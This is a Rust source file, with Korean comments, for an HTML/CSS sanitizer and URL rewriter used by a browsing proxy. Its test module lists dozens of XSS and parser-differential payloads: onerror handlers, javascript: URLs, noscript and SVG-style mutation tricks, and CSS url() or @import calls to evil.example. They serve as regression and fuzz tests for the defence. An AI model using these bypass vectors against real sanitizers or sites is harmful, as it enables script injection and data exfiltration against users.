//! HTML/CSS 정화기와 URL 재작성기.
//!
//! 목표: 렌더링하는 브라우저가 MOSAIC을 거치지 않고는 단 한 바이트도 외부로 보내지 못하게 하고, 스크립트를 실행하지
//! 못하게 하는 것. 파서는 WHATWG HTML 토크나이저(html5ever)와 WHATWG URL
//! 파서(url)를 쓴다. 정화기 우회의 대부분은 "정화기가 이해한 문서"와 "브라우저가 이해한 문서"의 차이(파서 차이)에서
//! 나오므로, 브라우저와 같은 명세의 파서를 쓰는 것이 가장 강한 방어다. 그 위에 다음을 더한다.
//! - 태그·속성 이름은 안전한 문자만 허용한다 (재직렬화 때 이름이 문맥을 깨지 못하게).
//! - SVG/MathML(외부 콘텐츠) 안의 `<style>`은 HTML과 달리 원문 텍스트가 아니므로 원문 모드로 바꾸지 않는다.
//! - `<style>` 본문의 `<`는 CSS 이스케이프(`\3c `)로 바꾼다. 어떤 문맥에서도 태그가 되지 못한다.
//! - CSS 이스케이프로 숨긴 `url(`(예: `u\72l(`)을 풀어서 검사하고, URL 문자열을 받는 `image-set()`은 무력화한다.
//! - 마지막 방어선은 서버가 붙이는 CSP `default-src 'self'; script-src 'none'`이다.

use std::cell::RefCell;
use std::collections::BTreeMap;
use std::sync::LazyLock;

use html5ever::tokenizer::states::RawKind;
use html5ever::tokenizer::{
    BufferQueue, CharacterTokens, CommentToken, DoctypeToken, EOFToken, EndTag, NullCharacterToken, ParseError,
    StartTag, Tag, TagToken, Token, TokenSink, TokenSinkResult, Tokenizer, TokenizerOpts,
};
use regex::Regex;
use url::Url;

const DROP_WITH_CONTENT: &[&str] = &[
    "script",
    "iframe",
    "frame",
    "frameset",
    "object",
    "applet",
    "noembed",
    "noframes",
    "template",
    "portal",
    "fencedframe",
];
// SVG SMIL 애니메이션은 href 등 속성을 실행 중에 바꿀 수 있어(정화 이후에!) 링크 재작성을 우회한다 → 태그를 버린다
const DROP_TAG: &[&str] =
    &["embed", "base", "param", "set", "animate", "animatemotion", "animatetransform", "animatecolor", "discard"];
const FRAME_TAGS: &[&str] = &["iframe", "frame", "frameset", "object", "applet", "portal", "fencedframe", "embed"];
const URL_ATTRS: &[&str] = &[
    "href",
    "xlink:href",
    "src",
    "action",
    "data",
    "poster",
    "background",
    "cite",
    "longdesc",
    "usemap",
    "codebase",
    "profile",
    "icon",
    "archive",
    "classid",
    "itemtype",
    "itemid",
    "attributionsrc",
];
const UNWRAP: &[&str] = &["noscript"];
const VOID: &[&str] =
    &["area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta", "param", "source", "track", "wbr"];
const DROP_ATTRS: &[&str] = &[
    "srcdoc",
    "formaction",
    "ping",
    "integrity",
    "nonce",
    "xmlns:xlink",
    "download",
    "manifest",
    "http-equiv",
    "dynsrc",
    "lowsrc",
    "attributename",
    "values",
    "from",
    "to",
    "by",
    "target",
];
const RES_TAGS: &[&str] = &[
    "img",
    "source",
    "video",
    "audio",
    "track",
    "input",
    "link",
    "image",
    "use",
    "body",
    "table",
    "td",
    "th",
    "feimage",
    "pattern",
    "lineargradient",
    "radialgradient",
    "filter",
    "textpath",
    "mpath",
    "tref",
    "script",
    "cursor",
    "font-face-uri",
];
const BAD_SCHEMES: &[&str] = &["javascript:", "vbscript:", "livescript:", "file:", "blob:", "filesystem:"];

#[allow(clippy::unwrap_used)] // 상수 정규식
static CSS_URL: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#"(?is)url\(\s*(['"]?)(.*?)['"]?\s*\)"#).unwrap());
#[allow(clippy::unwrap_used)]
static CSS_IMPORT: LazyLock<Regex> = LazyLock::new(|| Regex::new(r#"(?i)@import\s+(['"])(.*?)['"]"#).unwrap());
#[allow(clippy::unwrap_used)]
static CSS_URL_OPEN: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)url\(").unwrap());
#[allow(clippy::unwrap_used)]
static CSS_AT_IMPORT: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)@import").unwrap());
#[allow(clippy::unwrap_used)]
static CSS_BAD: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)expression\s*\(|behavior\s*:|-moz-binding|(-webkit-)?image-set\s*\(").unwrap());
#[allow(clippy::unwrap_used)]
static CSS_ESC: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\\([0-9a-fA-F]{1,6})[ \t\n\r\x0c]?|\\([^\n0-9a-fA-F])").unwrap());

pub struct Rewriter {
    pub prefix: String,
    pub top: String,
}

pub fn enc(s: &str) -> String {
    url::form_urlencoded::byte_serialize(s.as_bytes()).collect::<String>().replace('+', "%20")
}

impl Rewriter {
    pub fn new(prefix: &str, top: &str) -> Self {
        Self { prefix: prefix.into(), top: top.into() }
    }
    pub fn nav(&self, u: &str) -> String {
        format!("{}/view?u={}", self.prefix, enc(u))
    }
    pub fn res(&self, u: &str) -> String {
        format!("{}/res?u={}&top={}", self.prefix, enc(u), enc(&self.top))
    }
}

pub fn escape_text(s: &str) -> String {
    let mut o = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '&' => o.push_str("&amp;"),
            '<' => o.push_str("&lt;"),
            '>' => o.push_str("&gt;"),
            c => o.push(c),
        }
    }
    o
}

pub fn escape_attr(s: &str) -> String {
    let mut o = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '&' => o.push_str("&amp;"),
            '<' => o.push_str("&lt;"),
            '>' => o.push_str("&gt;"),
            '"' => o.push_str("&quot;"),
            '\'' => o.push_str("&#x27;"),
            c => o.push(c),
        }
    }
    o
}

/// 절대 URL(http/https/data) 또는 문서 내부 참조("#...")로 정리한다. 그 밖의 스킴과 해석 불가는 None.
pub fn clean_url(raw: &str, base: &Url) -> Option<String> {
    // 브라우저처럼: 앞뒤 C0 제어문자·공백 제거, 내부의 탭·개행 제거
    let u: String = raw.trim_matches(|c: char| c <= ' ').chars().filter(|c| !matches!(c, '\t' | '\n' | '\r')).collect();
    let low: String = u.to_lowercase().chars().filter(|c| *c > ' ').collect();
    if u.is_empty() || BAD_SCHEMES.iter().any(|s| low.starts_with(s)) {
        return None;
    }
    if low.starts_with('#') {
        return Some(u);
    }
    let abs = base.join(&u).ok()?;
    matches!(abs.scheme(), "http" | "https" | "data").then(|| abs.to_string())
}

/// 식별자 문자로 풀리는 CSS 이스케이프만 푼다 (`u\72l(` → `url(`). 따옴표·괄호 등은 그대로 둔다.
fn unescape_css_idents(css: &str) -> String {
    if !css.contains('\\') {
        return css.to_string();
    }
    CSS_ESC
        .replace_all(css, |c: &regex::Captures| {
            let ch = if let Some(h) = c.get(1) {
                u32::from_str_radix(h.as_str(), 16).ok().and_then(char::from_u32)
            } else {
                c.get(2).and_then(|m| m.as_str().chars().next())
            };
            match ch {
                Some(ch) if ch.is_ascii_alphanumeric() || ch == '-' || ch == '_' || ch == '@' => ch.to_string(),
                _ => c.get(0).map_or(String::new(), |m| m.as_str().to_string()),
            }
        })
        .into_owned()
}

pub fn rewrite_css(css: &str, base: &Url, rw: &Rewriter) -> String {
    let css = unescape_css_idents(css);
    let css = CSS_BAD.replace_all(&css, "/*blocked*/(");
    let css = CSS_URL.replace_all(&css, |c: &regex::Captures| {
        let raw = c.get(2).map_or("", |m| m.as_str());
        match clean_url(raw, base) {
            None => "url()".to_string(),
            Some(u) if u.starts_with('#') => format!("url(\"{}\")", u.replace(['"', '\\', '\n'], "")),
            Some(u) if u.starts_with("data:") => {
                if u.starts_with("data:image/") {
                    format!("url(\"{}\")", u.replace(['"', '\\', '\n'], ""))
                } else {
                    "url()".to_string()
                }
            }
            Some(u) => format!("url(\"{}\")", rw.res(&u)),
        }
    });
    let css = CSS_IMPORT.replace_all(&css, |c: &regex::Captures| {
        match clean_url(c.get(2).map_or("", |m| m.as_str()), base) {
            Some(u) if !u.starts_with('#') && !u.starts_with("data:") => format!("@import \"{}\"", rw.res(&u)),
            _ => String::new(),
        }
    });
    // 기본 거부: 위에서 재작성되지 않은 @import (닫히지 않은 문자열 — CSS에서는 EOF로 끝나는 문자열도 유효하다 —
    // 이나 그 밖의 형태)는 우리 프록시 경로를 가리키지 않으면 무력화한다.
    let ok1 = format!("\"{}/res?", rw.prefix);
    let ok2 = format!("url(\"{}/res?", rw.prefix);
    let mut out = String::with_capacity(css.len());
    let mut rest: &str = &css;
    while let Some(m) = CSS_AT_IMPORT.find(rest) {
        let after = rest[m.end()..].trim_start();
        out.push_str(&rest[..m.start()]);
        out.push_str(if after.starts_with(&ok1) || after.starts_with(&ok2) { m.as_str() } else { "@blocked-import" });
        rest = &rest[m.end()..];
    }
    out.push_str(rest);
    // 같은 이유로 url( 도 기본 거부: 닫히지 않은 url(...) 은 EOF까지가 URL이 된다. 위에서 만든 형태만 남긴다.
    let allowed = [format!("\"{}/res?", rw.prefix), "\"#".to_string(), "\"data:image/".to_string(), ")".to_string()];
    let mut fin = String::with_capacity(out.len());
    let mut rest: &str = &out;
    while let Some(m) = CSS_URL_OPEN.find(rest) {
        let after = &rest[m.end()..];
        fin.push_str(&rest[..m.start()]);
        fin.push_str(if allowed.iter().any(|a| after.starts_with(a.as_str())) { m.as_str() } else { "blocked-url(" });
        rest = after;
    }
    fin.push_str(rest);
    fin
}

fn safe_name(n: &str, attr: bool) -> bool {
    let mut it = n.chars();
    let first_ok = it.next().is_some_and(|c| c.is_ascii_alphabetic() || (attr && (c == '_' || c == ':')));
    first_ok && it.all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == ':' || c == '.')
}

#[derive(Default)]
pub struct Blocked {
    pub scripts: u32,
    pub handlers: u32,
    pub frames: u32,
    pub bad_urls: u32,
    pub animations: u32,
    pub refresh: u32,
}

struct State {
    base: Url,
    out: String,
    skip: u32,
    in_style: bool,
    /// SVG/MathML 안의 `<style>`: 원문 텍스트가 아니라 문자 데이터와 자식 태그로 읽히지만 브라우저는 그 텍스트를
    /// CSS로 적용한다. 자식 태그는 버리고 텍스트를 모아 CSS로 재작성한 뒤 이스케이프해서 내보낸다.
    in_foreign_style: bool,
    style_buf: String,
    foreign: u32,
    injected: bool,
    toolbar: String,
    blocked: Blocked,
}

struct Sink<'a> {
    st: RefCell<State>,
    rw: &'a Rewriter,
}

impl Sink<'_> {
    fn flush_style(st: &mut State, rw: &Rewriter) {
        let css = std::mem::take(&mut st.style_buf);
        let out = rewrite_css(&css, &st.base, rw).replace('<', "\\3c ");
        st.out.push_str(&out);
        st.in_style = false;
    }

    /// 외부 콘텐츠의 `<style>`을 닫는다. 내용은 텍스트 하나로만 나가므로 브라우저가 보는 CSS는 재작성한 그대로다.
    fn flush_foreign_style(st: &mut State, rw: &Rewriter) {
        let css = std::mem::take(&mut st.style_buf);
        let out = escape_text(&rewrite_css(&css, &st.base, rw));
        st.out.push_str(&out);
        st.out.push_str("</style>");
        st.in_foreign_style = false;
    }

    fn inject(st: &mut State) {
        if !st.injected {
            let t = std::mem::take(&mut st.toolbar);
            st.out.push_str(&t);
            st.injected = true;
        }
    }

    fn start(&self, st: &mut State, tag: &Tag) -> TokenSinkResult<()> {
        let name = tag.name.to_ascii_lowercase();
        let name = name.as_ref();
        if st.in_foreign_style {
            return TokenSinkResult::Continue; // 외부 콘텐츠 <style> 안의 태그는 버린다 (텍스트는 CSS로 모은다)
        }
        if st.skip > 0 {
            if DROP_WITH_CONTENT.contains(&name) && !tag.self_closing {
                st.skip += 1;
            }
            return raw_state(name, st.foreign);
        }
        if DROP_WITH_CONTENT.contains(&name) {
            if name == "script" {
                st.blocked.scripts += 1;
            } else {
                st.blocked.frames += 1;
            }
            if !tag.self_closing {
                st.skip = 1;
                return raw_state(name, st.foreign);
            }
            return TokenSinkResult::Continue;
        }
        if FRAME_TAGS.contains(&name) {
            st.blocked.frames += 1;
        }
        if DROP_TAG.contains(&name) && !matches!(name, "base" | "param" | "embed") {
            st.blocked.animations += 1;
        }
        if DROP_TAG.contains(&name) || UNWRAP.contains(&name) || !safe_name(name, false) {
            if name == "base" {
                for a in &tag.attrs {
                    if &*a.name.local == "href" {
                        if let Some(u) =
                            clean_url(&a.value, &st.base).filter(|u| !u.starts_with("data:") && !u.starts_with('#'))
                        {
                            if let Ok(b) = Url::parse(&u) {
                                st.base = b;
                            }
                        }
                    }
                }
            }
            return TokenSinkResult::Continue;
        }
        let get = |k: &str| {
            tag.attrs.iter().find(|a| a.name.local.as_ref().eq_ignore_ascii_case(k)).map(|a| a.value.to_string())
        };
        if name == "meta" {
            if get("http-equiv").is_some_and(|v| v.to_lowercase().contains("refresh")) {
                st.blocked.refresh += 1;
            }
            if get("http-equiv").is_some()
                || get("charset").is_some()
                || get("name").is_some_and(|v| v.eq_ignore_ascii_case("mosaic-blocked"))
            {
                return TokenSinkResult::Continue;
            }
        }
        if name == "link" {
            let rel = get("rel").unwrap_or_default().to_lowercase();
            if !(rel.contains("stylesheet") || rel.contains("icon")) {
                return TokenSinkResult::Continue;
            }
        }
        let mut attrs: BTreeMap<String, String> = BTreeMap::new(); // 중복 속성 제거 (첫 값 유지)
        let mut order: Vec<String> = vec![];
        for a in &tag.attrs {
            let k = a.name.local.to_ascii_lowercase().to_string();
            let v = a.value.to_string();
            if attrs.contains_key(&k) || !safe_name(&k, true) {
                continue;
            }
            if k.starts_with("on") {
                st.blocked.handlers += 1;
                continue;
            }
            if DROP_ATTRS.contains(&k.as_str()) || (name == "form" && (k == "action" || k == "method")) {
                continue;
            }
            let v = if k == "srcset" || k == "imagesrcset" {
                v.split(',')
                    .filter_map(|item| {
                        let mut bits = item.split_whitespace();
                        let u = clean_url(bits.next()?, &st.base)?;
                        (!u.starts_with("data:") && !u.starts_with('#')).then(|| {
                            std::iter::once(self.rw.res(&u))
                                .chain(bits.map(str::to_string))
                                .collect::<Vec<_>>()
                                .join(" ")
                        })
                    })
                    .collect::<Vec<_>>()
                    .join(", ")
            } else if k == "style" {
                rewrite_css(&v, &st.base, self.rw)
            } else if URL_ATTRS.contains(&k.as_str()) {
                let Some(u) = clean_url(&v, &st.base) else {
                    if !v.trim().is_empty() {
                        st.blocked.bad_urls += 1;
                    }
                    continue;
                };
                if u.starts_with('#') {
                    u // 문서 내부 참조 (SVG gradient, 앵커 등)
                } else if name == "a" || name == "area" {
                    self.rw.nav(&u)
                } else if u.starts_with("data:") {
                    if name != "img" || !u.starts_with("data:image/") {
                        st.blocked.bad_urls += 1;
                        continue;
                    }
                    u
                } else if RES_TAGS.contains(&name) {
                    self.rw.res(&u)
                } else {
                    self.rw.nav(&u) // 그 밖의 URL 속성은 이동으로 취급. 원본 URL은 절대 남기지 않는다
                }
            } else {
                v
            };
            order.push(k.clone());
            attrs.insert(k, v);
        }
        let mut s = format!("<{name}");
        for k in &order {
            if let Some(v) = attrs.get(k) {
                s.push_str(&format!(" {k}=\"{}\"", escape_attr(v)));
            }
        }
        if name == "form" {
            let action = get("action")
                .and_then(|a| clean_url(&a, &st.base))
                .filter(|u| !u.starts_with('#'))
                .unwrap_or_else(|| st.base.to_string());
            let post = get("method").is_some_and(|m| m.eq_ignore_ascii_case("post"));
            s.push_str(&format!(
                " action=\"{}/form\" method=\"{}\">",
                escape_attr(&self.rw.prefix),
                if post { "post" } else { "get" }
            ));
            s.push_str(&format!("<input type=\"hidden\" name=\"__mosaic_u\" value=\"{}\"", escape_attr(&action)));
        }
        s.push_str(if tag.self_closing && VOID.contains(&name) { " />" } else { ">" });
        st.out.push_str(&s);
        if (name == "svg" || name == "math") && !tag.self_closing {
            st.foreign += 1;
        }
        if name == "body" {
            Self::inject(st);
        }
        if tag.self_closing {
            return TokenSinkResult::Continue;
        }
        if name == "style" {
            if st.foreign == 0 {
                st.in_style = true;
            } else {
                st.in_foreign_style = true;
            }
        }
        match name {
            "title" | "textarea" if st.foreign == 0 => TokenSinkResult::RawData(RawKind::Rcdata),
            "xmp" | "style" if st.foreign == 0 => TokenSinkResult::RawData(RawKind::Rawtext),
            "plaintext" if st.foreign == 0 => TokenSinkResult::Plaintext,
            _ => TokenSinkResult::Continue,
        }
    }

    fn end(&self, st: &mut State, tag: &Tag) {
        let name = tag.name.to_ascii_lowercase();
        let name = name.as_ref();
        if st.in_foreign_style {
            if name == "style" {
                Self::flush_foreign_style(st, self.rw);
            }
            return;
        }
        if st.skip > 0 {
            if DROP_WITH_CONTENT.contains(&name) {
                st.skip -= 1;
            }
            return;
        }
        if DROP_TAG.contains(&name) || UNWRAP.contains(&name) || VOID.contains(&name) || !safe_name(name, false) {
            return;
        }
        if name == "style" && st.in_style {
            Self::flush_style(st, self.rw);
        }
        if (name == "svg" || name == "math") && st.foreign > 0 {
            st.foreign -= 1;
        }
        st.out.push_str(&format!("</{name}>"));
    }
}

/// 버려지는 원문 요소(script 등)의 내용을 브라우저처럼 원문 텍스트로 소비하게 한다. 그렇지 않으면 그 안의
/// `</script>`가 아닌 태그 모양 문자열이 태그로 해석되어, 버린 범위가 브라우저와 어긋난다.
fn raw_state(name: &str, foreign: u32) -> TokenSinkResult<()> {
    if foreign > 0 {
        return TokenSinkResult::Continue;
    }
    match name {
        "script" => TokenSinkResult::RawData(RawKind::ScriptData),
        "iframe" | "noembed" | "noframes" => TokenSinkResult::RawData(RawKind::Rawtext),
        _ => TokenSinkResult::Continue,
    }
}

impl TokenSink for Sink<'_> {
    type Handle = ();

    fn process_token(&self, token: Token, _line: u64) -> TokenSinkResult<()> {
        let Ok(mut st) = self.st.try_borrow_mut() else { return TokenSinkResult::Continue };
        match token {
            TagToken(tag) => match tag.kind {
                StartTag => return self.start(&mut st, &tag),
                EndTag => self.end(&mut st, &tag),
            },
            CharacterTokens(t) => {
                if st.skip == 0 {
                    if st.in_style || st.in_foreign_style {
                        st.style_buf.push_str(&t); // 끝 태그에서 한 번에 재작성 (조각 경계에서 url( 가 갈리지 않게)
                    } else {
                        st.out.push_str(&escape_text(&t));
                    }
                }
            }
            DoctypeToken(_) => {
                if st.out.is_empty() {
                    st.out.push_str("<!DOCTYPE html>");
                }
            }
            CommentToken(_) | NullCharacterToken | ParseError(_) | EOFToken => {}
        }
        TokenSinkResult::Continue
    }

    fn adjusted_current_node_present_but_not_in_html_namespace(&self) -> bool {
        // SVG/MathML 안의 CDATA는 문자 데이터다 (브라우저와 같게). 그 결과는 이스케이프되어 나간다.
        self.st.try_borrow().map(|s| s.foreign > 0).unwrap_or(false)
    }
}

/// 문서를 정화한다. 반환: (정화된 HTML, 차단 통계)
pub fn sanitize_html(doc: &str, base: &Url, rw: &Rewriter, toolbar: &str) -> (String, Blocked) {
    let sink = Sink {
        st: RefCell::new(State {
            base: base.clone(),
            out: String::with_capacity(doc.len() + toolbar.len() + 256),
            skip: 0,
            in_style: false,
            in_foreign_style: false,
            style_buf: String::new(),
            foreign: 0,
            injected: false,
            toolbar: toolbar.to_string(),
            blocked: Blocked::default(),
        }),
        rw,
    };
    let tok = Tokenizer::new(sink, TokenizerOpts::default());
    let q = BufferQueue::default();
    q.push_back(doc.into());
    let _ = tok.feed(&q);
    tok.end();
    let mut st = tok.sink.st.into_inner();
    if st.in_style {
        Sink::flush_style(&mut st, rw);
        st.out.push_str("</style>");
    }
    if st.in_foreign_style {
        Sink::flush_foreign_style(&mut st, rw);
    }
    if !st.injected {
        let at = if st.out.starts_with("<!") { st.out.find('>').map_or(0, |i| i + 1) } else { 0 };
        let t = std::mem::take(&mut st.toolbar);
        st.out.insert_str(at, &t);
    }
    let b = &st.blocked;
    // 셸이 읽어 "차단됨" 배지에 보여 준다. 페이지가 같은 이름의 meta를 넣어 위조하는 것은 위에서 막았다.
    st.out.push_str(&format!(
        "<meta name=\"mosaic-blocked\" content=\"scripts={};handlers={};frames={};bad_urls={};animations={};refresh={}\">",
        b.scripts, b.handlers, b.frames, b.bad_urls, b.animations, b.refresh
    ));
    (st.out, st.blocked)
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;

    fn s(doc: &str) -> String {
        let base = Url::parse("https://example.com/dir/page.html").unwrap();
        sanitize_html(doc, &base, &Rewriter::new("/T", "example.com"), "<div id=bar></div>").0
    }

    /// 출력을 브라우저와 같은 토크나이저로 다시 읽어, 실제로 만들어지는 태그·속성을 검사한다.
    type TagSeen = (String, Vec<(String, String)>);

    #[derive(Default)]
    struct Collect {
        tags: RefCell<Vec<TagSeen>>,
        /// (CSS, 외부 콘텐츠 안인가)
        style: RefCell<Vec<(String, bool)>>,
        in_style: RefCell<bool>,
        foreign: RefCell<u32>,
    }
    impl TokenSink for Collect {
        type Handle = ();
        fn process_token(&self, t: Token, _: u64) -> TokenSinkResult<()> {
            match t {
                TagToken(tag) if tag.kind == StartTag => {
                    let n = tag.name.to_string();
                    self.tags.borrow_mut().push((
                        n.clone(),
                        tag.attrs.iter().map(|a| (a.name.local.to_string(), a.value.to_string())).collect(),
                    ));
                    if (n == "svg" || n == "math") && !tag.self_closing {
                        *self.foreign.borrow_mut() += 1;
                    }
                    let foreign = *self.foreign.borrow() > 0;
                    if n == "style" && !tag.self_closing {
                        // 외부 콘텐츠의 <style>도 브라우저는 그 텍스트를 CSS로 적용한다
                        *self.in_style.borrow_mut() = true;
                        self.style.borrow_mut().push((String::new(), foreign));
                    }
                    if foreign {
                        return TokenSinkResult::Continue;
                    }
                    return match n.as_str() {
                        "style" => TokenSinkResult::RawData(RawKind::Rawtext),
                        "title" | "textarea" => TokenSinkResult::RawData(RawKind::Rcdata),
                        _ => TokenSinkResult::Continue,
                    };
                }
                TagToken(tag) => {
                    if (&*tag.name == "svg" || &*tag.name == "math") && *self.foreign.borrow() > 0 {
                        *self.foreign.borrow_mut() -= 1;
                    }
                    *self.in_style.borrow_mut() = false;
                }
                CharacterTokens(c) if *self.in_style.borrow() => {
                    if let Some(last) = self.style.borrow_mut().last_mut() {
                        last.0.push_str(&c);
                    }
                }
                _ => {}
            }
            TokenSinkResult::Continue
        }
    }

    fn safe_url(v: &str) -> bool {
        v.is_empty() || v.starts_with("/T/") || v.starts_with('#') || v.starts_with("data:image/")
    }

    fn assert_css_inert(css: &str, element: bool) {
        let low = css.to_lowercase();
        assert!(!low.contains("expression(") && !low.contains("image-set(") && !low.contains("-moz-binding"), "{css}");
        for m in Regex::new(r"(?i)(?:^|[^a-z0-9_-])url\(\s*([^)]*)(?:\)|$)")
            .unwrap()
            .captures_iter(&unescape_css_idents(css))
        {
            let v = m[1].trim_matches(|c| c == '"' || c == '\'');
            assert!(safe_url(v), "css leak {v} in {css}");
        }
        for m in Regex::new(r#"(?i)@import\s*(?:url\()?\s*['"]?([^'"\s)]*)"#)
            .unwrap()
            .captures_iter(&unescape_css_idents(css))
        {
            assert!(m[1].starts_with("/T/"), "import leak {css}");
        }
        // 요소 본문에서만 의미가 있다 (속성값 안의 '<'는 &lt;로 이스케이프되어 나간다)
        assert!(!element || !css.contains('<'), "tag-like text in style: {css}");
    }

    fn assert_inert(out: &str) {
        let tok = Tokenizer::new(Collect::default(), TokenizerOpts::default());
        let q = BufferQueue::default();
        q.push_back(out.into());
        let _ = tok.feed(&q);
        tok.end();
        for (name, attrs) in tok.sink.tags.borrow().iter() {
            assert!(
                ![
                    "script",
                    "iframe",
                    "object",
                    "embed",
                    "base",
                    "frame",
                    "applet",
                    "animate",
                    "set",
                    "animatemotion",
                    "animatetransform",
                    "portal",
                    "template"
                ]
                .contains(&name.as_str()),
                "<{name}> survived in {out}"
            );
            if name == "meta" {
                assert!(attrs.iter().all(|(k, _)| k != "http-equiv"), "{out}");
            }
            for (k, v) in attrs {
                assert!(!k.starts_with("on"), "handler {k} in {out}");
                assert!(!["srcdoc", "formaction", "ping", "attributename"].contains(&k.as_str()), "{k} in {out}");
                if URL_ATTRS.contains(&k.as_str()) {
                    assert!(safe_url(v), "leaky url {k}={v} in {out}");
                }
                if k == "srcset" {
                    for part in v.split(',') {
                        assert!(safe_url(part.split_whitespace().next().unwrap_or("")), "srcset {v}");
                    }
                }
                if k == "style" {
                    assert_css_inert(v, false);
                }
            }
        }
        for (css, foreign) in tok.sink.style.borrow().iter() {
            assert_css_inert(css, !foreign); // 외부 콘텐츠에서 텍스트의 '<'는 이스케이프되어 나가므로 태그가 아니다
        }
    }

    #[test]
    fn basic() {
        let o =
            s(r#"<!doctype html><html><head><script>alert(1)</script><style>a{background:url(/x.png)}</style></head>
<body onload="x()"><a href="/next">n</a><img src="https://cdn.example/i.png" onerror="y()">
<iframe src="https://evil"></iframe><form action="/login" method="post"><input name=a></form></body></html>"#);
        assert_inert(&o);
        assert!(o.contains("/T/view?u=https%3A%2F%2Fexample.com%2Fnext"));
        assert!(o.contains("/T/res?u=https%3A%2F%2Fcdn.example%2Fi.png&amp;top=example.com"));
        assert!(o.contains(r#"action="/T/form" method="post""#));
        assert!(o.contains("<div id=bar></div>"));
        assert!(o.contains("scripts=1;handlers=2;frames=1"));
    }

    #[test]
    fn mutation_and_differential_vectors() {
        let vectors = [
            r#"<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>"#,
            r#"<svg><style><img src=x onerror=alert(1)></style></svg>"#,
            r#"<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>"#,
            r#"<svg><![CDATA[<img src=x onerror=alert(1)>]]></svg>"#,
            r#"<a href="jav&#x09;ascript:alert(1)">x</a>"#,
            r#"<a href="  &#106;avascript:alert(1)">x</a>"#,
            r#"<a href="java
script:alert(1)">x</a>"#,
            r#"<img src="//evil.example/p.png">"#,
            r#"<div style="background:u\72l(https://evil.example/x)">"#,
            r#"<div style="background-image:image-set('https://evil.example/x' 1x)">"#,
            r#"<style>@import 'https://evil.example/a.css'; b{background:url("https://evil.example/b")}</style>"#,
            r#"<style></style><img src=x onerror=alert(1)></style>"#,
            r#"<title><img src=x onerror=alert(1)></title>"#,
            r#"<textarea></textarea><script>alert(1)</script>"#,
            r#"<script><!--<script></script><img src=x onerror=alert(1)>--></script>"#,
            r#"<svg><animate attributeName=href to=javascript:alert(1) /><a><text>x</text></a></svg>"#,
            r#"<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>"#,
            r#"<base href="https://evil.example/"><img src="a.png">"#,
            r#"<meta http-equiv="refresh" content="0;url=https://evil.example">"#,
            r#"<img srcset="https://evil.example/a.png 1x, javascript:alert(1) 2x">"#,
            r#"<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/y">"#,
            r#"<img src="x" o"nerror="alert(1)">"#,
            r#"<img/src="x"/onerror=alert(1)>"#,
            r#"<video poster="https://evil.example/p"><source src="https://evil.example/v"></video>"#,
            r#"<link rel=prefetch href="https://evil.example/">"#,
            r#"<a href="data:text/html,<script>alert(1)</script>">x</a>"#,
            r#"<form action="javascript:alert(1)"><button formaction="https://evil.example">x</button></form>"#,
            r#"<plaintext><img src=x onerror=alert(1)>"#,
            r#"<xmp><img src=x onerror=alert(1)></xmp>"#,
            r#"<iframe srcdoc="<script>alert(1)</script>"></iframe>"#,
            r#"<div style="width:expression(alert(1))"></div>"#,
            r#"<style>@import 'https://evil.example/eof-terminated"#,
            r#"<style>b{background:url(https://evil.example/eof-url"#,
            r#"<div style="background:url(https://evil.example/eof-attr"></div>"#,
            r#"<style>@import url(https://evil.example/u.css</style>"#,
            r#"<style>@\69mport "https://evil.example/esc.css";</style>"#,
            r#"<div style="@import 'https://evil.example/x"></div>"#,
            // SVG/MathML의 <style>도 CSS로 적용된다 (원문 텍스트가 아닐 뿐)
            r#"<svg><style>@import url(https://evil.example/a.css); a{background:url(https://evil.example/x)}</style></svg>"#,
            r#"<svg><style>a{background:u<a/>rl(https://evil.example/split)}</style></svg>"#,
            r#"<svg><style>a{background:u&#x72;l(https://evil.example/ent)}</style></svg>"#,
            r#"<math><style>a{background:url(//evil.example/m)}</style></math>"#,
            r#"<svg><style>@import 'https://evil.example/eof-in-svg"#,
            r#"<svg><style><![CDATA[a{background:url(https://evil.example/cdata)}]]></style></svg>"#,
            r#"<svg><style></style><style>b{background:url(https://evil.example/second)}</style></svg>"#,
        ];
        for v in vectors {
            assert_inert(&s(v));
        }
    }

    #[test]
    fn no_panic_on_garbage() {
        for doc in [
            "<",
            "<a",
            "<a href",
            "<a href='",
            "</",
            "<!--",
            "<![CDATA[",
            "<svg><math></svg></math>",
            "\0\0<\0>",
            "<style>",
            "<script>",
            "<textarea>",
            "<plaintext>",
            "&#xffffffff;&#0;&",
        ] {
            assert_inert(&s(doc));
        }
    }

    #[test]
    fn css_rewrite() {
        let base = Url::parse("https://example.com/css/a.css").unwrap();
        let rw = Rewriter::new("/T", "example.com");
        let o = rewrite_css("a{background:url('../i.png')} @import \"b.css\"; c{x:url(data:text/html,hi)}", &base, &rw);
        assert!(o.contains("/T/res?u=https%3A%2F%2Fexample.com%2Fi.png"));
        assert!(o.contains("@import \"/T/res?u=https%3A%2F%2Fexample.com%2Fcss%2Fb.css"));
        assert!(o.contains("url()"));
    }

    proptest::proptest! {
        #![proptest_config(proptest::prelude::ProptestConfig { cases: 2000, ..Default::default() })]

        /// 공격 조각을 무작위로 이어 붙인 문서. 어떤 조합에서도 정화 결과는 무해해야 한다.
        #[test]
        fn random_attack_soup_is_inert(parts in proptest::collection::vec(0usize..PIECES.len(), 0..40)) {
            let doc: String = parts.iter().map(|i| PIECES[*i]).collect();
            assert_inert(&s(&doc));
        }

        #[test]
        fn arbitrary_text_never_panics(doc in "\\PC{0,400}") {
            assert_inert(&s(&doc));
        }
    }

    const PIECES: &[&str] = &[
        "<",
        ">",
        "/",
        "\"",
        "'",
        "=",
        " ",
        "\n",
        "\t",
        "\0",
        "&",
        "#",
        ";",
        "x",
        "<!--",
        "-->",
        "<![CDATA[",
        "]]>",
        "<!doctype html>",
        "<script>",
        "</script>",
        "<style>",
        "</style>",
        "<svg>",
        "</svg>",
        "<math>",
        "</math>",
        "<noscript>",
        "</noscript>",
        "<title>",
        "</title>",
        "<textarea>",
